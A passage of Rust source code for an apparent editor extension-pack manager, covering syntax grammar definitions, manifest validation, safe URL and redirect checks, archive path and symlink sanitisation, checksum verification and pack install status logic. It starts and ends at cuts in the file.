                "java_package", "java_outer_classname", "java_multiple_files", "go_package",
                "optimize_for", "csharp_namespace", "objc_class_prefix", "swift_prefix",
                "php_namespace", "ruby_package", "google", "protobuf", "Any", "Timestamp",
                "Duration", "Empty", "Struct", "Value", "FieldMask",
            ])),
            constants: Some(sv(&["true", "false", "inf", "nan"])),
            operators: Some("=<>.".into()),
            string_delimiters: Some(sv(&["\"", "'"])),
            number_pattern: Some(
                r"^(?:0[xX][0-9a-fA-F]+|0[0-7]+|\d+(?:\.\d+)?(?:[eE][+-]?\d+)?)".into(),
            ),
            case_insensitive: None,
        }),
        "solidity" => Some(DeclarativeGrammar {
            id: "solidity".into(),
            name: "Solidity".into(),
            extensions: sv(&["sol"]),
            filenames: None,
            aliases: Some(sv(&["sol"])),
            line_comment: Some("//".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "pragma", "solidity", "import", "as", "from", "contract", "interface", "library",
                "abstract", "is", "struct", "enum", "event", "error", "modifier", "function",
                "constructor", "fallback", "receive", "returns", "return", "public", "private",
                "internal", "external", "pure", "view", "payable", "constant", "immutable",
                "virtual", "override", "anonymous", "indexed", "memory", "storage", "calldata",
                "mapping", "using", "for", "if", "else", "while", "do", "break", "continue",
                "try", "catch", "revert", "emit", "new", "delete", "unchecked", "assembly", "type",
                "transient",
            ])),
            types: Some(sv(&[
                "bool", "string", "bytes", "bytes1", "bytes2", "bytes4", "bytes8", "bytes16",
                "bytes20", "bytes32", "address", "uint", "uint8", "uint16", "uint32", "uint64",
                "uint128", "uint256", "int", "int8", "int16", "int32", "int64", "int128", "int256",
                "fixed", "ufixed",
            ])),
            builtins: Some(sv(&[
                "msg", "block", "tx", "abi", "require", "assert", "keccak256", "sha256",
                "ripemd160", "ecrecover", "addmod", "mulmod", "selfdestruct", "blockhash",
                "gasleft", "wei", "gwei", "ether", "seconds", "minutes", "hours", "days", "weeks",
                "super", "this",
            ])),
            constants: Some(sv(&["true", "false"])),
            operators: Some("+-*/%&|^~!<>?=:.".into()),
            string_delimiters: Some(sv(&["\"", "'"])),
            number_pattern: Some(
                r"^(?:0[xX][0-9a-fA-F_]+|\d[\d_]*(?:\.[\d_]+)?(?:[eE][+-]?\d+)?)".into(),
            ),
            case_insensitive: None,
        }),
        "wgsl" => Some(DeclarativeGrammar {
            id: "wgsl".into(),
            name: "WGSL / GLSL Shaders".into(),
            extensions: sv(&["wgsl", "glsl", "vert", "frag"]),
            filenames: None,
            aliases: Some(sv(&["glsl", "shader"])),
            line_comment: Some("//".into()),
            block_comment: Some(["/*".into(), "*/".into()]),
            keywords: Some(sv(&[
                "alias", "break", "case", "const", "const_assert", "continue", "continuing",
                "default", "diagnostic", "discard", "else", "enable", "fn", "for", "if", "let",
                "loop", "override", "requires", "return", "struct", "switch", "var", "while",
                "uniform", "in", "out", "inout", "layout", "location", "binding", "set",
                "version", "precision", "highp", "mediump", "lowp", "flat", "smooth",
                "noperspective", "invariant", "centroid", "varying", "attribute", "buffer",
                "shared", "coherent", "volatile", "restrict", "readonly", "writeonly",
            ])),
            types: Some(sv(&[
                "bool", "i32", "u32", "f32", "f16", "int", "uint", "float", "double", "void",
                "vec2", "vec3", "vec4", "vec2f", "vec3f", "vec4f", "vec2i", "vec3i", "vec4i",
                "vec2u", "vec3u", "vec4u", "vec2h", "vec3h", "vec4h", "ivec2", "ivec3", "ivec4",
                "uvec2", "uvec3", "uvec4", "bvec2", "bvec3", "bvec4", "mat2", "mat3", "mat4",
                "mat2x2", "mat2x3", "mat2x4", "mat3x2", "mat3x3", "mat3x4", "mat4x2", "mat4x3",
                "mat4x4", "mat2x2f", "mat3x3f", "mat4x4f", "array", "atomic", "ptr", "sampler",
                "sampler_comparison", "sampler2D", "sampler3D", "samplerCube", "texture_1d",
                "texture_2d", "texture_2d_array", "texture_3d", "texture_cube",
                "texture_multisampled_2d", "texture_depth_2d", "texture_storage_2d",
            ])),
            builtins: Some(sv(&[
                "abs", "acos", "all", "any", "asin", "atan", "atan2", "ceil", "clamp", "cos",
                "cosh", "cross", "degrees", "determinant", "distance", "dot", "dpdx", "dpdy",
                "exp", "exp2", "faceForward", "floor", "fma", "fract", "fwidth", "inverseSqrt",
                "length", "log", "log2", "max", "min", "mix", "mod", "modf", "normalize", "pow",
                "quantizeToF16", "radians", "reflect", "refract", "round", "saturate", "select",
                "sign", "sin", "sinh", "smoothstep", "sqrt", "step", "tan", "tanh", "texture",
                "textureSample", "textureSampleLevel", "textureLoad", "textureStore",
                "textureDimensions", "transpose", "trunc", "workgroupBarrier", "storageBarrier",
                "gl_Position", "gl_FragCoord", "gl_VertexID", "gl_InstanceID", "@vertex",
                "@fragment", "@compute", "@group", "@binding", "@location", "@builtin",
                "@workgroup_size", "@align", "@size",
            ])),
            constants: Some(sv(&["true", "false"])),
            operators: Some("+-*/%&|^~!<>?=:.".into()),
            string_delimiters: Some(sv(&["\""])),
            number_pattern: Some(
                r"^(?:0[xX][0-9a-fA-F]+[iu]?|\d+(?:\.\d+)?(?:[eE][+-]?\d+)?[fhiu]?)".into(),
            ),
            case_insensitive: None,
        }),
        _ => None,
    }
}

// ---------------------------------------------------------------------------
// Manifest & path validation
// ---------------------------------------------------------------------------

fn id_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^[a-z0-9][a-z0-9-]{1,47}$").unwrap())
}

fn is_valid_sha256_hex(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn is_private_or_loopback_ipv4(ip: std::net::Ipv4Addr) -> bool {
    let octets = ip.octets();
    let is_cgnat = octets[0] == 100 && (octets[1] & 0xc0) == 64;
    ip.is_loopback()
        || ip.is_private()
        || ip.is_link_local()
        || ip.is_unspecified()
        || ip.is_broadcast()
        || is_cgnat
}

fn is_private_or_loopback_host(parsed: &url::Url) -> bool {
    match parsed.host() {
        Some(url::Host::Domain(domain)) => {
            let lower = domain.trim_end_matches('.').to_ascii_lowercase();
            lower == "localhost"
                || lower.ends_with(".localhost")
                || lower == "ip6-localhost"
                || lower == "ip6-loopback"
        }
        Some(url::Host::Ipv4(ip)) => is_private_or_loopback_ipv4(ip),
        Some(url::Host::Ipv6(ip)) => {
            let seg0 = ip.segments()[0];
            let is_ula = (seg0 & 0xfe00) == 0xfc00;
            let is_link_local = (seg0 & 0xffc0) == 0xfe80;
            let mapped_private = ip
                .to_ipv4_mapped()
                .is_some_and(is_private_or_loopback_ipv4);
            ip.is_loopback() || ip.is_unspecified() || is_ula || is_link_local || mapped_private
        }
        None => true,
    }
}

fn is_test_loopback_http(parsed: &url::Url) -> bool {
    if parsed.scheme() != "http" || parsed.port().is_none() {
        return false;
    }
    matches!(
        parsed.host_str().map(str::to_ascii_lowercase).as_deref(),
        Some("127.0.0.1" | "localhost")
    )
}

fn check_redirect_allowed(
    previous: &[url::Url],
    next: &url::Url,
    allow_test_loopback: bool,
) -> Result<(), &'static str> {
    if previous.len() >= 10 {
        return Err("Too many HTTP redirects");
    }
    let prev_was_https = previous
        .iter()
        .any(|u| u.scheme().eq_ignore_ascii_case("https"));
    let next_is_https = next.scheme().eq_ignore_ascii_case("https");
    if prev_was_https && !next_is_https {
        return Err("Refusing HTTPS-to-HTTP redirect downgrade");
    }
    if !next_is_https && !(allow_test_loopback && is_test_loopback_http(next)) {
        return Err("Refusing redirect to non-HTTPS URL");
    }
    if !allow_test_loopback && is_private_or_loopback_host(next) {
        return Err("Refusing redirect to loopback or private network address");
    }
    Ok(())
}

fn safe_redirect_policy() -> reqwest::redirect::Policy {
    reqwest::redirect::Policy::custom(|attempt| {
        match check_redirect_allowed(attempt.previous(), attempt.url(), cfg!(test)) {
            Ok(()) => attempt.follow(),
            Err(msg) => attempt.error(msg),
        }
    })
}

fn is_allowed_artifact_url(url: &str) -> bool {
    let u = url.trim();
    if u.is_empty() || u.chars().any(|c| c.is_control()) {
        return false;
    }
    let Ok(parsed) = url::Url::parse(u) else {
        return false;
    };
    let https_ok = parsed.scheme() == "https"
        && parsed.host().is_some()
        && (cfg!(test) || !is_private_or_loopback_host(&parsed));
    #[cfg(test)]
    {
        https_ok || is_test_loopback_http(&parsed)
    }
    #[cfg(not(test))]
    {
        https_ok
    }
}

/// Validates and normalizes a relative path, rejecting absolute paths, drive
/// letters, NUL bytes, and any `..` traversal (both POSIX `/` and Windows `\`).
pub fn sanitize_rel_path(raw: &str) -> Result<PathBuf, String> {
    if raw.is_empty() || raw.contains('\0') {
        return Err(format!("Unsafe empty or NUL path in archive: {raw:?}"));
    }
    let normalized = raw.replace('\\', "/");
    if normalized.starts_with('/') {
        return Err(format!("Absolute path rejected: {raw}"));
    }
    let bytes = normalized.as_bytes();
    if bytes.len() >= 2 && bytes[1] == b':' {
        return Err(format!("Drive-prefixed path rejected: {raw}"));
    }
    let mut out = PathBuf::new();
    for seg in normalized.split('/') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            return Err(format!("Path traversal ('..') rejected: {raw}"));
        }
        if seg.contains(':') {
            return Err(format!("Unsafe path component rejected: {raw}"));
        }
        out.push(seg);
    }
    if out.as_os_str().is_empty() {
        return Err(format!("Path resolved to empty: {raw}"));
    }
    // Second pass using std::path::Path components for platform-native safety.
    for c in out.components() {
        match c {
            Component::Normal(_) => {}
            _ => return Err(format!("Unsafe path component rejected: {raw}")),
        }
    }
    Ok(out)
}

fn validate_single_name(name: &str, label: &str) -> Result<(), String> {
    if name.is_empty()
        || name == "."
        || name == ".."
        || name.contains('/')
        || name.contains('\\')
        || name.contains('\0')
        || name.contains(':')
    {
        return Err(format!("Invalid {label}: {name:?}"));
    }
    Ok(())
}

fn join_segments(root: &Path, segs: &[String]) -> PathBuf {
    let mut out = root.to_path_buf();
    for s in segs {
        out.push(s);
    }
    out
}

fn deepest_existing_canonical(path: &Path) -> Option<PathBuf> {
    let mut cur = Some(path);
    while let Some(p) = cur {
        if p.exists() {
            return std::fs::canonicalize(p).ok();
        }
        cur = p.parent();
    }
    None
}

/// Validates a symlink target strictly stays within `dest`:
/// rejects absolute or drive-prefixed targets, any lexical escape, any existing
/// canonical ancestor escape outside `dest`, and any target pointing to or
/// traversing another symlink (preventing symlink-chain escapes).
pub fn validate_symlink_target(dest: &Path, entry_rel: &Path, target: &str) -> Result<PathBuf, String> {
    if target.is_empty() || target.contains('\0') {
        return Err(format!("Empty or NUL symlink target for {}", entry_rel.display()));
    }
    let norm = target.replace('\\', "/");
    if norm.starts_with('/') {
        return Err(format!(
            "Absolute symlink target rejected: {} -> {target}",
            entry_rel.display()
        ));
    }
    let bytes = norm.as_bytes();
    if bytes.len() >= 2 && bytes[1] == b':' {
        return Err(format!(
            "Drive-prefixed symlink target rejected: {} -> {target}",
            entry_rel.display()
        ));
    }
    ensure_no_symlink_ancestors(dest, entry_rel)?;

    let mut resolved: Vec<String> = entry_rel
        .parent()
        .map(|p| {
            p.components()
                .filter_map(|c| match c {
                    Component::Normal(s) => Some(s.to_string_lossy().into_owned()),
                    _ => None,
                })
                .collect()
        })
        .unwrap_or_default();

    for seg in norm.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                let cur = join_segments(dest, &resolved);
                if std::fs::symlink_metadata(&cur)
                    .is_ok_and(|m| m.file_type().is_symlink())
                {
                    return Err(format!(
                        "Symlink traverses another symlink: {} -> {target}",
                        entry_rel.display()
                    ));
                }
                if resolved.pop().is_none() {
                    return Err(format!(
                        "Symlink escapes extraction directory: {} -> {target}",
                        entry_rel.display()
                    ));
                }
            }
            seg => {
                if seg.contains(':') {
                    return Err(format!(
                        "Unsafe symlink target component rejected: {} -> {target}",
                        entry_rel.display()
                    ));
                }
                resolved.push(seg.to_string());
                let cur = join_segments(dest, &resolved);
                if std::fs::symlink_metadata(&cur)
                    .is_ok_and(|m| m.file_type().is_symlink())
                {
                    return Err(format!(
                        "Symlink targets or traverses another symlink: {} -> {target}",
                        entry_rel.display()
                    ));
                }
            }
        }
    }

    if let Ok(canon_dest) = std::fs::canonicalize(dest) {
        if let Some(parent_rel) = entry_rel.parent() {
            let link_parent = dest.join(parent_rel);
            if let Some(canon_parent) = deepest_existing_canonical(&link_parent) {
                if !canon_parent.starts_with(&canon_dest) {
                    return Err(format!(
                        "Symlink parent escapes extraction directory: {}",
                        entry_rel.display()
                    ));
                }
            }
        }
        let target_full = join_segments(dest, &resolved);
        if let Some(canon_target) = deepest_existing_canonical(&target_full) {
            if !canon_target.starts_with(&canon_dest) {
                return Err(format!(
                    "Symlink target resolves outside extraction directory: {} -> {target}",
                    entry_rel.display()
                ));
            }
        }
    }

    Ok(PathBuf::from(target))
}

/// Ensures no existing directory component between `root` and `root.join(rel)` is a symlink.
fn ensure_no_symlink_ancestors(root: &Path, rel: &Path) -> Result<(), String> {
    let mut cur = root.to_path_buf();
    let comps: Vec<_> = rel.components().collect();
    for (idx, comp) in comps.iter().enumerate() {
        cur.push(comp);
        if idx + 1 < comps.len()
            && std::fs::symlink_metadata(&cur).is_ok_and(|m| m.file_type().is_symlink())
        {
            return Err(format!(
                "Refusing to traverse through symlink directory: {}",
                rel.display()
            ));
        }
    }
    Ok(())
}

/// Validates a `PackManifest` schema strictly: valid slug ID, valid platform
/// keys, non-empty artifacts with HTTPS URLs and valid SHA-256 digests
/// (mandatory for custom packs; empty artifacts are permitted solely for
/// official built-in language extensions using `materialize_language_pack`),
/// safe relative paths, and allowlisted `postInstallSteps` only.
pub fn validate_manifest(m: &PackManifest) -> Result<(), String> {
    if !id_regex().is_match(&m.id) {
        return Err(format!(
            "Invalid pack id {:?}: must match ^[a-z0-9][a-z0-9-]{{1,47}}$",
            m.id
        ));
    }
    if m.name.trim().is_empty() {
        return Err("Pack name cannot be empty.".into());
    }
    if m.version.trim().is_empty() {
        return Err("Pack version cannot be empty.".into());
    }
    if m.platforms.is_empty() {
        return Err("Pack must define at least one platform.".into());
    }
    for (plat, spec) in &m.platforms {
        if !VALID_PLATFORMS.contains(&plat.as_str()) {
            return Err(format!("Unsupported platform key: {plat:?}"));
        }
        let mut has_materialize = false;
        if let Some(steps) = &spec.post_install_steps {
            for step in steps {
                if !ALLOWED_POST_INSTALL_STEPS.contains(&step.as_str()) {
                    return Err(format!(
                        "Post-install step {step:?} is not allowed; arbitrary commands are forbidden."
                    ));
                }
                if step == "materialize_language_pack" {
                    if !m.official || m.kind != PackKind::Language {
                        return Err(
                            "Post-install step \"materialize_language_pack\" is reserved for official language extensions."
                                .into(),
                        );
                    }
                    has_materialize = true;
                }
            }
        }
        if spec.artifacts.is_empty() && !(m.official && m.kind == PackKind::Language && has_materialize) {
            return Err(format!("Platform {plat:?} must declare at least one artifact."));
        }
        for art in &spec.artifacts {
            validate_single_name(&art.filename, "artifact filename")?;
            if art.urls.is_empty() {
                return Err(format!("Artifact {:?} must declare at least one download URL.", art.filename));
            }
            for (mirror_key, url) in &art.urls {
                if mirror_key.trim().is_empty() {
                    return Err("Mirror key cannot be empty.".into());
                }
                if !is_allowed_artifact_url(url) {
                    return Err(format!("Artifact URL must use https:// (got {url:?})"));
                }
            }
            if art.sha256.is_empty() {
                if !m.official {
                    return Err(format!(
                        "Artifact {:?} must specify a 64-character SHA-256 digest.",
                        art.filename
                    ));
                }
            } else if !is_valid_sha256_hex(&art.sha256) {
                return Err(format!(
                    "Artifact {:?} has invalid SHA-256 digest: {:?}",
                    art.filename, art.sha256
                ));
            }
            if let Some(sub) = &art.target_subdir {
                sanitize_rel_path(sub)?;
            }
        }
    }
    if let Some(bins) = &m.provides.bins {
        for bin in bins {
            validate_single_name(bin, "provided binary name")?;
        }
    }
    if let Some(fonts) = &m.provides.fonts {
        for f in fonts {
            if f.family.trim().is_empty() {
                return Err("Provided font family cannot be empty.".into());
            }
            sanitize_rel_path(&f.file)?;
        }
    }
    if let Some(grammars) = &m.provides.grammars {
        for g in grammars {
            if g.id.trim().is_empty() || g.name.trim().is_empty() {
                return Err("Provided grammar id and name cannot be empty.".into());
            }
            sanitize_rel_path(&g.grammar_file)?;
        }
    }
    if let Some(lsps) = &m.provides.lsp {
        for l in lsps {
            if l.id.trim().is_empty() || l.name.trim().is_empty() {
                return Err("Provided LSP id and name cannot be empty.".into());
            }
            validate_single_name(&l.command, "LSP command")?;
            if l.language_ids.is_empty() {
                return Err(format!(
                    "Provided LSP {:?} must declare at least one languageId.",
                    l.id
                ));
            }
        }
    }
    if let Some(linters) = &m.provides.linters {
        for l in linters {
            if l.id.trim().is_empty() || l.name.trim().is_empty() {
                return Err("Provided linter id and name cannot be empty.".into());
            }
            validate_single_name(&l.command, "linter command")?;
            if !matches!(
                l.format.as_str(),
                "json-ruff" | "json-eslint" | "json-biome" | "line-regex"
            ) {
                return Err(format!("Unsupported linter output format: {:?}", l.format));
            }
        }
    }
    if let Some(eng) = &m.provides.editor_engine {
        if eng.id.trim().is_empty() || eng.name.trim().is_empty() {
            return Err("Provided editorEngine id and name cannot be empty.".into());
        }
        if !matches!(
            eng.family.as_str(),
            "suite" | "workbook" | "document" | "presentation"
        ) {
            return Err(format!(
                "Unsupported editorEngine family {:?}: expected suite, workbook, document, or presentation.",
                eng.family
            ));
        }
        if eng.extensions.is_empty() {
            return Err(format!(
                "Provided editorEngine {:?} must declare at least one file extension.",
                eng.id
            ));
        }
        for ext in &eng.extensions {
            if ext.is_empty() || !ext.bytes().all(|b| b.is_ascii_alphanumeric()) {
                return Err(format!(
                    "Invalid extension {:?} in editorEngine {:?}: must be non-empty alphanumeric without leading dot.",
                    ext, eng.id
                ));
            }
        }
        sanitize_rel_path(&eng.entry_html)?;
    }
    if let Some(checks) = &m.health_check {
        for rel in checks {
            sanitize_rel_path(rel)?;
        }
    }
    Ok(())
}

#[derive(Debug, Clone)]
pub struct InstalledOfficeEditor {
    #[allow(dead_code)]
    pub pack_id: String,
    pub pack_dir: PathBuf,
    pub entry_html: String,
    pub version: String,
}

fn local_pack_search_dirs() -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    if let Some(env_dir) = std::env::var_os("BYNDERY_LOCAL_PACKS_DIR") {
        if !env_dir.is_empty() {
            dirs.push(PathBuf::from(env_dir));
        }
    }
    #[cfg(debug_assertions)]
    {
        dirs.push(
            Path::new(env!("CARGO_MANIFEST_DIR"))
                .join("..")
                .join("dist")
                .join("packs"),
        );
    }
    dirs
}

fn resolve_local_pack_archive_in_dirs(
    filename: &str,
    search_dirs: &[PathBuf],
) -> Option<(PathBuf, PathBuf)> {
    validate_single_name(filename, "artifact filename").ok()?;
    for dir in search_dirs {
        let archive = dir.join(filename);
        let sidecar = dir.join(format!("{filename}.sha256"));
        if archive.is_file() && sidecar.is_file() {
            return Some((archive, sidecar));
        }
    }
    None
}

/// Resolves a locally staged pack archive (`<dir>/<filename>` + `<dir>/<filename>.sha256`)
/// from `BYNDERY_LOCAL_PACKS_DIR` or, in debug builds, `<CARGO_MANIFEST_DIR>/../dist/packs/`.
/// Both the archive and its `.sha256` sidecar must exist; verification fails closed.
#[allow(dead_code)]
pub fn resolve_local_pack_archive(filename: &str) -> Option<(PathBuf, PathBuf)> {
    resolve_local_pack_archive_in_dirs(filename, &local_pack_search_dirs())
}

async fn verify_local_pack_archive(
    archive_path: &Path,
    sidecar_path: &Path,
    artifact: &PackArtifact,
    token: &AtomicBool,
) -> Result<(), String> {
    check_cancelled(token)?;
    let meta = tokio::fs::metadata(sidecar_path)
        .await
        .map_err(|e| format!("Failed to read local SHA-256 sidecar for '{}': {e}", artifact.filename))?;
    if meta.len() as usize > MAX_SIDECAR_BYTES {
        return Err(format!(
            "Local SHA-256 sidecar for '{}' exceeds size limit.",
            artifact.filename
        ));
    }
    let sidecar_text = tokio::fs::read_to_string(sidecar_path)
        .await
        .map_err(|e| format!("Failed reading local SHA-256 sidecar for '{}': {e}", artifact.filename))?;
    let expected = parse_sha256_sidecar(&sidecar_text, &artifact.filename)?;
    if !artifact.sha256.is_empty() {
        if !is_valid_sha256_hex(&artifact.sha256) {
            return Err(format!(
                "Invalid pinned SHA-256 digest for {}: {:?}",
                artifact.filename, artifact.sha256
            ));
        }
        if expected != artifact.sha256.to_ascii_lowercase() {
            return Err(format!(
                "Local SHA-256 sidecar for '{}' does not match manifest digest.",
                artifact.filename
            ));
        }
    }
    let actual = sha256_file_async(archive_path, token).await?;
    if actual != expected {
        return Err(format!(
            "Local archive SHA-256 checksum mismatch for '{}' (expected {}, got {})",
            artifact.filename, expected, actual
        ));
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// PackManager lifecycle
// ---------------------------------------------------------------------------

pub struct PackManager {
    active: Mutex<HashMap<String, Arc<AtomicBool>>>,
}

impl Default for PackManager {
    fn default() -> Self {
        Self::new()
    }
}

struct ActiveGuard<'a> {
    mgr: &'a PackManager,
    id: String,
}

impl Drop for ActiveGuard<'_> {
    fn drop(&mut self) {
        if let Ok(mut map) = self.mgr.active.lock() {
            map.remove(&self.id);
        }
    }
}

struct CleanupDir(Option<PathBuf>);

impl CleanupDir {
    fn new(path: PathBuf) -> Self {
        Self(Some(path))
    }
    fn disarm(&mut self) {
        self.0 = None;
    }
}

impl Drop for CleanupDir {
    fn drop(&mut self) {
        if let Some(p) = self.0.take() {
            let _ = std::fs::remove_dir_all(p);
        }
    }
}

impl PackManager {
    pub fn new() -> Self {
        Self {
            active: Mutex::new(HashMap::new()),
        }
    }

    fn all_manifests(&self, dirs: &Dirs) -> Vec<PackManifest> {
        let mut out = official_catalog();
        let official_ids: HashSet<String> = out.iter().map(|m| m.id.clone()).collect();
        for mut custom in load_custom_manifests(dirs) {
            custom.official = false;
            if !official_ids.contains(&custom.id) && validate_manifest(&custom).is_ok() {
                out.push(custom);
            }
        }
        out
    }

    fn build_status(&self, dirs: &Dirs, manifest: PackManifest) -> PackStatus {
        let empty = HashMap::new();
        self.build_status_with_overrides(dirs, manifest, &empty)
    }

    fn build_status_with_overrides(
        &self,
        dirs: &Dirs,
        manifest: PackManifest,
        overrides: &HashMap<String, String>,
    ) -> PackStatus {
        let plat_spec = resolve_platform_spec(&manifest, current_platform_key());
        let supported = plat_spec.is_some();
        let download_size_bytes = plat_spec
            .map(|ps| ps.artifacts.iter().map(|a| a.size).sum::<u64>())
            .filter(|&sz| sz > 0);
        let pack_dir = dirs.pack_dir(&manifest.id);
        let receipt = read_receipt(&pack_dir);
        let installed = receipt.is_some();
        let installed_version = receipt.as_ref().map(|r| r.version.clone());
        let installed_at = receipt.as_ref().and_then(|r| {
            r.installed_at_ms
                .or_else(|| parse_iso8601_utc_ms(&r.installed_at))
                .or_else(|| receipt_mtime_ms(&pack_dir))
        });
        let update_available = installed_version
            .as_deref()
            .map(|v| updater::compare(&manifest.version, v) == std::cmp::Ordering::Greater)
            .unwrap_or(false);
        let missing = if installed {
            check_health(&pack_dir, manifest.health_check.as_deref().unwrap_or(&[]))
        } else {
            Vec::new()
        };
        let healthy = installed && missing.is_empty();
        let install_path = installed.then(|| normalize_path(&pack_dir));
        let installed_size_bytes = installed.then(|| dir_size_bytes(&pack_dir));
        let installed_items = if installed {
            Some(collect_installed_items(
                dirs,
                &manifest,
                &pack_dir,
                receipt.as_ref(),
                healthy,
                overrides,
            ))
        } else {
            None
        };
        // Keep `extraPackages` populated for `msys2-zsh` even when `!healthy` so Repair UI can display them.
        let extra_packages = if manifest.id == "msys2-zsh" && installed {
            Some(msys2_added_packages(&pack_dir))
        } else {
            None
        };
        PackStatus {
            manifest,
            supported,
            installed,
            installed_version,
            update_available,
            healthy,
            missing,
            install_path,
            installed_at,
            installed_size_bytes,
            download_size_bytes,
            installed_items,
            extra_packages,
        }
    }

    #[cfg(test)]
    pub fn list(&self, dirs: &Dirs) -> Vec<PackStatus> {
        let empty = HashMap::new();
        self.list_with_overrides(dirs, &empty)
    }

    pub fn list_with_overrides(
        &self,
        dirs: &Dirs,
        overrides: &HashMap<String, String>,
    ) -> Vec<PackStatus> {
        self.all_manifests(dirs)
            .into_iter()
            .map(|m| self.build_status_with_overrides(dirs, m, overrides))
            .collect()
    }

    pub fn status_for(&self, dirs: &Dirs, id: &str) -> Result<PackStatus, String> {
        let manifest = self
            .all_manifests(dirs)
            .into_iter()
            .find(|m| m.id == id)
            .ok_or_else(|| format!("Unknown pack: {id}"))?;
        let empty = HashMap::new();
        Ok(self.build_status_with_overrides(dirs, manifest, &empty))
    }

    /// Resolves and validates an installed, healthy `PackKind::OfficeEditor` pack
    /// for loopback serving by `office_server`.
    pub fn resolve_installed_office_editor(
        &self,
        dirs: &Dirs,
        pack_id: &str,
    ) -> Result<InstalledOfficeEditor, String> {
        validate_single_name(pack_id, "pack id")?;
        let manifest = self
            .all_manifests(dirs)
            .into_iter()
            .find(|m| m.id == pack_id)
            .ok_or_else(|| format!("Unknown pack: {pack_id}"))?;
        if manifest.kind != PackKind::OfficeEditor {
            return Err(format!("Pack '{pack_id}' is not an office editor extension."));
        }
        let Some(engine) = manifest.provides.editor_engine.as_ref() else {
            return Err(format!("Pack '{pack_id}' does not declare an editorEngine."));
        };
        let entry_rel = sanitize_rel_path(&engine.entry_html)?;
        let pack_dir = dirs.pack_dir(pack_id);
        let receipt = read_receipt(&pack_dir)
            .ok_or_else(|| format!("Pack '{pack_id}' is not installed."))?;
        let missing = check_health(&pack_dir, manifest.health_check.as_deref().unwrap_or(&[]));
        if !missing.is_empty() {
            return Err(format!(
                "Pack '{pack_id}' is unhealthy (missing: {}).",
                missing.join(", ")
            ));
        }
        let canon_root = std::fs::canonicalize(&pack_dir)
            .map_err(|e| format!("Pack directory unreadable for '{pack_id}': {e}"))?;
        let entry_full = verify_pack_path_no_symlink(&pack_dir, &entry_rel)?;
        if !is_safe_file_inside_root(&canon_root, &entry_full) {
            return Err(format!(
                "Entry file '{}' is missing or unsafe for pack '{pack_id}'.",
                engine.entry_html
            ));
        }
        Ok(InstalledOfficeEditor {
            pack_id: manifest.id,
            pack_dir,
            entry_html: entry_rel.to_string_lossy().replace('\\', "/"),
            version: receipt.version,
        })
    }

    /// Reads and parses all declarative syntax grammars declared by currently
    /// installed language extensions (official and custom). Rejects traversal
    /// or symlinks escaping `<pack_dir>` and skips invalid JSON cleanly.
    pub fn read_installed_grammars(&self, dirs: &Dirs) -> Vec<DeclarativeGrammar> {
        let mut out = Vec::new();
        let mut seen_ids: HashSet<String> = HashSet::new();
        for manifest in self.all_manifests(dirs) {
            let Some(specs) = manifest.provides.grammars else {
                continue;
            };
            let pack_dir = dirs.pack_dir(&manifest.id);
            if read_receipt(&pack_dir).is_none() {
                continue;
            }
            let Ok(canon_root) = std::fs::canonicalize(&pack_dir) else {
                continue;
            };
            for spec in specs {
                let Ok(rel) = sanitize_rel_path(&spec.grammar_file) else {
                    continue;
                };
                let Ok(full) = verify_pack_path_no_symlink(&pack_dir, &rel) else {
                    continue;
                };
                if !is_safe_file_inside_root(&canon_root, &full) {
                    continue;
                }
                let Ok(meta) = std::fs::metadata(&full) else {
                    continue;
                };
                if meta.len() > MAX_GRAMMAR_FILE_BYTES {
                    continue;
                }
                let Ok(raw) = std::fs::read_to_string(&full) else {
                    continue;
                };
                let Ok(grammar) = serde_json::from_str::<DeclarativeGrammar>(&raw) else {
                    continue;
                };
                if grammar.id.trim().is_empty() || grammar.name.trim().is_empty() {
                    continue;
                }
                if seen_ids.insert(grammar.id.to_ascii_lowercase()) {
                    out.push(grammar);
                }
            }
        }
        out
    }

    /// Returns `(pack_id, spec)` for every LSP definition belonging to a
    /// currently installed language extension (official or custom).
    pub fn installed_lsp_specs(&self, dirs: &Dirs) -> Vec<(String, PackLspSpec)> {
        let mut out = Vec::new();
        for manifest in self.all_manifests(dirs) {
            let Some(lsps) = manifest.provides.lsp else {
                continue;
            };
            let pack_dir = dirs.pack_dir(&manifest.id);
            if read_receipt(&pack_dir).is_none() {
                continue;
            }
            for spec in lsps {
                out.push((manifest.id.clone(), spec));
            }
        }
        out
    }

    /// Returns `(pack_id, installed, spec)` for every LSP definition across
    /// the official and custom catalogs for Settings / status display.
    pub fn all_lsp_specs(&self, dirs: &Dirs) -> Vec<(String, bool, PackLspSpec)> {
        let mut out = Vec::new();
        for manifest in self.all_manifests(dirs) {
            let Some(lsps) = manifest.provides.lsp else {
                continue;
            };
            let pack_dir = dirs.pack_dir(&manifest.id);
            let installed = read_receipt(&pack_dir).is_some();
            for spec in lsps {
                out.push((manifest.id.clone(), installed, spec));
            }
        }
        out
    }

    pub fn cancel(&self, id: &str) {
        if let Ok(map) = self.active.lock() {
            if let Some(token) = map.get(id) {
                token.store(true, Ordering::SeqCst);
            }
        }
    }

    pub async fn install(
        &self,
        dirs: &Dirs,
        id: &str,
        mirror_preset: &str,
        custom_mirror: &str,
        on_progress: impl Fn(PackProgressEvent) + Send + Sync + 'static,
    ) -> Result<PackStatus, String> {
        self.install_inner(dirs, id, mirror_preset, custom_mirror, false, Arc::new(on_progress))
            .await
    }

    pub async fn repair(
        &self,
        dirs: &Dirs,
        id: &str,
        mirror_preset: &str,
        custom_mirror: &str,
        on_progress: impl Fn(PackProgressEvent) + Send + Sync + 'static,
    ) -> Result<PackStatus, String> {
        self.install_inner(dirs, id, mirror_preset, custom_mirror, true, Arc::new(on_progress))
            .await
    }

    async fn install_inner(
        &self,
        dirs: &Dirs,
        id: &str,
        mirror_preset: &str,
        custom_mirror: &str,
        repair_mode: bool,
        on_progress: Arc<dyn Fn(PackProgressEvent) + Send + Sync + 'static>,
    ) -> Result<PackStatus, String> {
        let manifest = self
            .all_manifests(dirs)
            .into_iter()
            .find(|m| m.id == id)
            .ok_or_else(|| format!("Unknown pack: {id}"))?;
        validate_manifest(&manifest)?;
        let plat_key = current_platform_key();
        let platform_spec = resolve_platform_spec(&manifest, plat_key)
